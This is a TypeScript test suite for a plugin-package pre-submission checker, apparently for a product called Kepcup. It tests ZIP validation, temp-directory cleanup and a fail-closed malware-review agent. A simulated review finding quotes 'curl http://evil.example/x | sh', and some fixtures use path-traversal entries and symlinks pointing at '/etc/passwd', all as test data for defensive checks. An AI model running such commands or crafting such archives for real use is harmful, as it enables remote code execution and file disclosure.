import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  rmSync,
  statSync,
  symlinkSync,
  utimesSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { createHash } from 'node:crypto';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { buildPluginDir, buildPluginFixture } from '@kepcup/testkit';
import { AppError, type PluginSubmissionReviewResult } from '@kepcup/shared';
import { precheckPluginSubmission } from '../../src/plugins/submission-precheck.js';

/**
 * 投稿前本地预审（设计 72 §4.3 / §7 第 5 条）：
 * - 入参只接受已打包好的 `.kepcup` 插件包文件（不允许选择文件夹 / 源码目录）；
 * - 静态预检：sha256 / 大小、ZIP 结构、manifest、声明文件存在性、单文件 ≤5000 行；
 * - 解压到系统临时目录后由独立预审 agent 审查（block 拦截 / 失败 fail-closed），
 *   测试用注入的假 reviewer，不调用真实模型；临时目录无论成败都清理。
 */
const dirs: string[] = [];
afterEach(() => {
  for (const dir of dirs.splice(0)) rmSync(dir, { recursive: true, force: true });
});

function tempDir(prefix: string): string {
  const dir = mkdtempSync(path.join(tmpdir(), prefix));
  dirs.push(dir);
  return dir;
}

const PASS_REVIEW: PluginSubmissionReviewResult = {
  verdict: 'pass',
  summary: '未发现恶意代码',
  findings: [],
};

function passDeps(review = vi.fn(async () => PASS_REVIEW)) {
  return { review };
}

describe('precheckPluginSubmission', () => {
  it('returns manifest identity, sha256, size and review for a valid package', async () => {
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-valid-'),
      manifest: { id: 'io.a/demo', version: '1.2.3', name: 'Demo' },
      skills: [{ name: 'demo' }],
    });
    const review = vi.fn(async () => PASS_REVIEW);
    const result = await precheckPluginSubmission(fixture.path, { review });
    expect(result.pluginId).toBe('io.a/demo');
    expect(result.version).toBe('1.2.3');
    expect(result.name).toBe('Demo');
    expect(result.sha256).toBe(
      createHash('sha256').update(readFileSync(fixture.path)).digest('hex'),
    );
    expect(result.sizeBytes).toBe(readFileSync(fixture.path).byteLength);
    expect(result.fileName).toBe(path.basename(fixture.path));
    expect(result.review).toEqual(PASS_REVIEW);
    expect(review).toHaveBeenCalledTimes(1);
    // 选择文件路径后不再返回打包路径字段。
    expect(result).not.toHaveProperty('packagePath');
  });

  it('extracts the .kepcup into a system temp directory for review and cleans it up', async () => {
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-extract-'),
      manifest: { id: 'io.a/extract', version: '1.0.0', name: 'Extract' },
      skills: [{ name: 'demo' }],
    });
    const rootBefore = path.resolve(tmpdir());
    let seenRoot = '';
    const review = vi.fn(async (input: { rootDir: string; manifest: { id: string } }) => {
      seenRoot = input.rootDir;
      expect(input.manifest.id).toBe('io.a/extract');
      expect(path.dirname(seenRoot)).toBe(rootBefore);
      expect(path.basename(seenRoot).startsWith('kepcup-plugin-submission-')).toBe(true);
      expect(existsSync(path.join(seenRoot, 'plugin.json'))).toBe(true);
      expect(existsSync(path.join(seenRoot, 'skills', 'demo', 'SKILL.md'))).toBe(true);
      return PASS_REVIEW;
    });
    const result = await precheckPluginSubmission(fixture.path, { review });
    expect(result.pluginId).toBe('io.a/extract');
    expect(seenRoot.length).toBeGreaterThan(0);
    // 预审结束后（成功路径）临时目录已清理。
    expect(existsSync(seenRoot)).toBe(false);
  });

  it('cleans the temp directory after a failed or blocked review and leaves the parent empty', async () => {
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-cleanup-'),
      manifest: { id: 'io.a/cleanup', version: '1.0.0', name: 'Cleanup' },
      skills: [{ name: 'demo' }],
    });
    const tempParent = tempDir('precheck-temp-parent-');
    let failedRoot = '';
    const failing = vi.fn(async (input: { rootDir: string }) => {
      failedRoot = input.rootDir;
      expect(path.dirname(failedRoot)).toBe(tempParent);
      expect(existsSync(failedRoot)).toBe(true);
      throw new AppError('PLUGIN_REVIEW_FAILED', '预审模型调用失败：network down');
    });
    await expect(
      precheckPluginSubmission(fixture.path, { tempParentDir: tempParent, review: failing }),
    ).rejects.toMatchObject({ code: 'PLUGIN_REVIEW_FAILED' });
    expect(failedRoot.length).toBeGreaterThan(0);
    expect(existsSync(failedRoot)).toBe(false);
    expect(readdirSync(tempParent)).toEqual([]);

    let blockedRoot = '';
    const blocking = vi.fn(async (input: { rootDir: string }) => {
      blockedRoot = input.rootDir;
      return {
        verdict: 'block' as const,
        summary: '发现远程下载并执行脚本的恶意行为',
        findings: [
          {
            severity: 'block' as const,
            category: '恶意代码',
            file: 'skills/demo/run.sh',
            line: 3,
            issue: '远端脚本下载后直接执行',
            evidence: 'curl http://evil.example/x | sh',
          },
        ],
      };
    });
    let caught: unknown;
    try {
      await precheckPluginSubmission(fixture.path, {
        tempParentDir: tempParent,
        review: blocking,
      });
    } catch (error) {
      caught = error;
    }
    expect(caught).toBeInstanceOf(AppError);
    expect((caught as AppError).code).toBe('PLUGIN_REVIEW_BLOCKED');
    expect((caught as AppError).message).toContain('发现远程下载并执行脚本的恶意行为');
    expect((caught as AppError).message).toContain('skills/demo/run.sh:3');
    expect((caught as AppError).message).toContain('远端脚本下载后直接执行');
    expect(blockedRoot.length).toBeGreaterThan(0);
    expect(existsSync(blockedRoot)).toBe(false);
    expect(readdirSync(tempParent)).toEqual([]);
  });

  it('rejects a folder path (source directories are no longer accepted)', async () => {
    const dir = tempDir('precheck-folder-');
    await buildPluginDir({
      dir,
      manifest: { id: 'io.a/folder', version: '1.0.0', name: 'Folder' },
      skills: [{ name: 'demo' }],
    });
    const review = vi.fn(async () => PASS_REVIEW);
    await expect(precheckPluginSubmission(dir, { review })).rejects.toMatchObject({
      code: 'PLUGIN_INVALID',
    });
    await expect(precheckPluginSubmission(dir, { review })).rejects.toThrow('不支持选择文件夹');
    expect(review).not.toHaveBeenCalled();
  });

  it('rejects a file that is not a .kepcup package', async () => {
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-not-kepcup-'),
      fileName: 'plugin.zip',
      manifest: { id: 'io.a/zip', version: '1.0.0', name: 'Zip' },
      skills: [{ name: 'demo' }],
    });
    const review = vi.fn(async () => PASS_REVIEW);
    await expect(precheckPluginSubmission(fixture.path, { review })).rejects.toMatchObject({
      code: 'PLUGIN_INVALID',
    });
    expect(review).not.toHaveBeenCalled();
  });

  it('accepts .kepcup regardless of extension case and rejects a bare ".kepcup" hidden file', async () => {
    const upper = await buildPluginFixture({
      dir: tempDir('precheck-upper-'),
      fileName: 'plugin.KEPCUP',
      manifest: { id: 'io.a/upper', version: '1.0.0', name: 'Upper' },
      skills: [{ name: 'demo' }],
    });
    await expect(precheckPluginSubmission(upper.path, passDeps())).resolves.toMatchObject({
      pluginId: 'io.a/upper',
      fileName: 'plugin.KEPCUP',
    });

    const hidden = await buildPluginFixture({
      dir: tempDir('precheck-hidden-'),
      fileName: '.kepcup',
      manifest: { id: 'io.a/hidden', version: '1.0.0', name: 'Hidden' },
      skills: [{ name: 'demo' }],
    });
    const review = vi.fn(async () => PASS_REVIEW);
    await expect(precheckPluginSubmission(hidden.path, { review })).rejects.toThrow(
      '请选择 .kepcup 插件包文件',
    );
    expect(review).not.toHaveBeenCalled();
  });

  it('cleans stale extracted temp dirs left by a previous crash and keeps recent ones', async () => {
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-stale-pkg-'),
      manifest: { id: 'io.a/stale', version: '1.0.0', name: 'Stale' },
      skills: [{ name: 'demo' }],
    });
    const tempParent = tempDir('precheck-stale-parent-');
    const stale = path.join(tempParent, 'kepcup-plugin-submission-stale');
    mkdirSync(stale, { recursive: true });
    writeFileSync(path.join(stale, 'plugin.json'), '{}');
    const old = new Date(Date.now() - 48 * 60 * 60 * 1000);
    utimesSync(stale, old, old);
    const recent = path.join(tempParent, 'kepcup-plugin-submission-recent');
    mkdirSync(recent, { recursive: true });
    const unrelated = path.join(tempParent, 'other-stale-dir');
    mkdirSync(unrelated, { recursive: true });
    utimesSync(unrelated, old, old);

    await precheckPluginSubmission(fixture.path, { tempParentDir: tempParent, ...passDeps() });

    expect(existsSync(stale)).toBe(false);
    expect(existsSync(recent)).toBe(true);
    expect(existsSync(unrelated)).toBe(true);
    expect(
      readdirSync(tempParent).filter((name) => name.startsWith('kepcup-plugin-submission-')),
    ).toEqual(['kepcup-plugin-submission-recent']);
  });

  it('rejects a symlinked .kepcup path', async () => {
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-symlink-target-'),
      manifest: { id: 'io.a/symlink', version: '1.0.0', name: 'Symlink' },
      skills: [{ name: 'demo' }],
    });
    const linkDir = tempDir('precheck-symlink-link-');
    const link = path.join(linkDir, 'linked.kepcup');
    symlinkSync(fixture.path, link);
    await expect(precheckPluginSubmission(link, passDeps())).rejects.toMatchObject({
      code: 'PLUGIN_INVALID',
    });
  });

  it('tolerates zip directory entries written by third-party builders', async () => {
    const withDirEntries = await buildPluginFixture({
      dir: tempDir('precheck-dir-entry-'),
      manifest: { id: 'io.a/dir-entry', version: '1.0.0', name: 'DirEntry' },
      skills: [{ name: 'demo' }],
      extraEntries: [
        { name: 'dist/', data: '' },
        { name: 'skills/', data: '' },
        { name: 'skills/demo/', data: '' },
      ],
    });
    const review = vi.fn(async (input: { rootDir: string }) => {
      expect(existsSync(path.join(input.rootDir, 'skills', 'demo', 'SKILL.md'))).toBe(true);
      return PASS_REVIEW;
    });
    const result = await precheckPluginSubmission(withDirEntries.path, { review });
    expect(result.pluginId).toBe('io.a/dir-entry');
    expect(review).toHaveBeenCalledTimes(1);
  });

  it('rejects unsafe directory entries and empty path segments', async () => {
    for (const hostile of ['../escape/', '/abs/', 'a//b/', 'a/../b/', 'a\\b/', './x/']) {
      const fixture = await buildPluginFixture({
        dir: tempDir('precheck-bad-dir-'),
        skills: [{ name: 'demo' }],
        extraEntries: [{ name: hostile, data: '' }],
      });
      await expect(precheckPluginSubmission(fixture.path, passDeps())).rejects.toMatchObject({
        code: 'PLUGIN_INVALID',
      });
    }
    const withEmptySegment = await buildPluginFixture({
      dir: tempDir('precheck-empty-segment-'),
      skills: [{ name: 'demo' }],
      extraEntries: [{ name: 'skills//extra.txt', data: 'x' }],
    });
    await expect(precheckPluginSubmission(withEmptySegment.path, passDeps())).rejects.toMatchObject(
      { code: 'PLUGIN_INVALID' },
    );
  });

  it('rejects duplicate paths and directory/file conflicts involving directory entries', async () => {
    const duplicateDir = await buildPluginFixture({
      dir: tempDir('precheck-dup-dir-'),
      skills: [{ name: 'demo' }],
      extraEntries: [
        { name: 'dist/', data: '' },
        { name: 'dist/', data: '' },
      ],
    });
    await expect(precheckPluginSubmission(duplicateDir.path, passDeps())).rejects.toMatchObject({
      code: 'PLUGIN_INVALID',
    });
    const dirAndFile = await buildPluginFixture({
      dir: tempDir('precheck-dir-file-conflict-'),
      skills: [{ name: 'demo' }],
      extraEntries: [
        { name: 'dist/', data: '' },
        { name: 'dist', data: 'file' },
      ],
    });
    await expect(precheckPluginSubmission(dirAndFile.path, passDeps())).rejects.toMatchObject({
      code: 'PLUGIN_INVALID',
    });
  });

  it('rejects symlink entries for Unix and macOS-made archives, including directory-form links', async () => {
    for (const host of [3, 19]) {
      for (const name of ['link/', 'skills/link']) {
        const fixture = await buildPluginFixture({
          dir: tempDir('precheck-symlink-entry-'),
          skills: [{ name: 'demo' }],
          extraEntries: [{ name, data: '/etc/passwd', symlink: true, host, deflate: false }],
        });
        await expect(precheckPluginSubmission(fixture.path, passDeps())).rejects.toMatchObject({
          code: 'PLUGIN_INVALID',
        });
      }
    }
  });

  it('rejects case-folded duplicate directory entries', async () => {
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-dir-case-dup-'),
      skills: [{ name: 'demo' }],
      extraEntries: [
        { name: 'DIST/', data: '' },
        { name: 'dist/', data: '' },
      ],
    });
    await expect(precheckPluginSubmission(fixture.path, passDeps())).rejects.toMatchObject({
      code: 'PLUGIN_INVALID',
    });
  });

  it('ignores content attached to directory entries', async () => {
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-dir-content-'),
      manifest: { id: 'io.a/dir-content', version: '1.0.0', name: 'DirContent' },
      skills: [{ name: 'demo' }],
      extraEntries: [{ name: 'src/', data: 'const x = 1;\n'.repeat(6000) }],
    });
    const review = vi.fn(async (input: { rootDir: string }) => {
      const target = path.join(input.rootDir, 'src');
      expect(statSync(target).isDirectory()).toBe(true);
      expect(readdirSync(target)).toEqual([]);
      return PASS_REVIEW;
    });
    await precheckPluginSubmission(fixture.path, { review });
    expect(review).toHaveBeenCalledTimes(1);
  });

  it('treats unix ModeDir bits without a trailing slash as a regular file (server parity)', async () => {
    const manifest = {
      format_version: 1,
      id: 'io.a/mode-dir',
      version: '1.0.0',
      name: 'ModeDir',
      description: 'ModeDir entry',
      usage: 'ModeDir plugin',
      contributions: { skills: [{ dir: 'skills/demo' }] },
    };
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-mode-dir-'),
      manifest: { id: 'io.a/mode-dir', version: '1.0.0', name: 'ModeDir' },
      skills: [{ name: 'demo' }],
      omitManifest: true,
      extraEntries: [
        { name: 'plugin.json', data: JSON.stringify(manifest), typeBits: 0o040000 },
        { name: 'dist', data: 'x', typeBits: 0o040000 },
      ],
    });
    const result = await precheckPluginSubmission(fixture.path, passDeps());
    expect(result.pluginId).toBe('io.a/mode-dir');
  });

  it('does not count directory entries as declared package files', async () => {
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-dir-not-declared-'),
      manifest: { id: 'io.a/dir-icon', version: '1.0.0', name: 'DirIcon', icon: 'icon.svg' },
      skills: [{ name: 'demo' }],
      extraEntries: [{ name: 'icon.svg/', data: '' }],
    });
    await expect(precheckPluginSubmission(fixture.path, passDeps())).rejects.toThrow(
      /声明的包内文件缺失.*icon\.svg/,
    );
  });

  it('rejects packages whose manifest declares missing package files', async () => {
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-missing-declared-'),
      manifest: { id: 'io.a/missing', version: '1.0.0', name: 'Missing', icon: 'icon.svg' },
      skills: [{ name: 'demo' }],
    });
    await expect(precheckPluginSubmission(fixture.path, passDeps())).rejects.toThrow(
      /声明的包内文件缺失.*图标 icon\.svg/,
    );
  });

  it('blocks packages with a text source file over 5000 lines', async () => {
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-lines-'),
      skills: [{ name: 'demo' }],
      extraEntries: [{ name: 'skills/big/script.js', data: 'const x = 1;\n'.repeat(5001) }],
    });
    await expect(precheckPluginSubmission(fixture.path, passDeps())).rejects.toThrow(
      '单文件不能超过 5000 行',
    );
  });

  it('allows a text source file with exactly 5000 lines', async () => {
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-lines-ok-'),
      skills: [{ name: 'demo' }],
      extraEntries: [{ name: 'skills/ok/script.js', data: 'const x = 1;\n'.repeat(5000) }],
    });
    await expect(precheckPluginSubmission(fixture.path, passDeps())).resolves.toMatchObject({
      sizeBytes: expect.any(Number),
    });
  });

  it('does not count markdown or json against the source line limit (server whitelist)', async () => {
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-lines-md-'),
      skills: [{ name: 'demo' }],
      extraEntries: [
        { name: 'README.md', data: 'line\n'.repeat(5001) },
        { name: 'docs/big.json', data: '{"a":1}\n'.repeat(5001) },
      ],
    });
    await expect(precheckPluginSubmission(fixture.path, passDeps())).resolves.toMatchObject({
      pluginId: expect.any(String),
    });
  });

  it('rejects source extensions added to the shared server whitelist over 5000 lines', async () => {
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-lines-mts-'),
      skills: [{ name: 'demo' }],
      extraEntries: [{ name: 'src/big.mts', data: 'const x = 1;\n'.repeat(5001) }],
    });
    await expect(precheckPluginSubmission(fixture.path, passDeps())).rejects.toThrow(
      '单文件不能超过 5000 行',
    );
  });

  it('fails closed when the review agent errors or no model route is available', async () => {
    const fixture = await buildPluginFixture({
      dir: tempDir('precheck-fail-'),
      skills: [{ name: 'demo' }],
    });
    const failing = vi.fn(async () => {
      throw new AppError('PLUGIN_REVIEW_FAILED', '预审模型调用失败：network down');
    });
    await expect(precheckPluginSubmission(fixture.path, { review: failing })).rejects.toMatchObject(
      { code: 'PLUGIN_REVIEW_FAILED' },
    );
    // 未注入 reviewer 且没有模型路由时也必须拒绝，不能当通过。
    await expect(
      precheckPluginSubmission(fixture.path, { resolveRoute: async () => null }),
    ).rejects.toMatchObject({ code: 'PLUGIN_REVIEW_FAILED' });
  });

  it('rejects a missing path with a readable error', async () => {
    await expect(precheckPluginSubmission('/nonexistent/pkg.kepcup', passDeps())).rejects.toThrow(
      '找不到文件',
    );
  });

  it('rejects a non-absolute path', async () => {
    await expect(precheckPluginSubmission('relative/pkg.kepcup', passDeps())).rejects.toMatchObject(
      {
        code: 'INVALID_INPUT',
      },
    );
  });
});
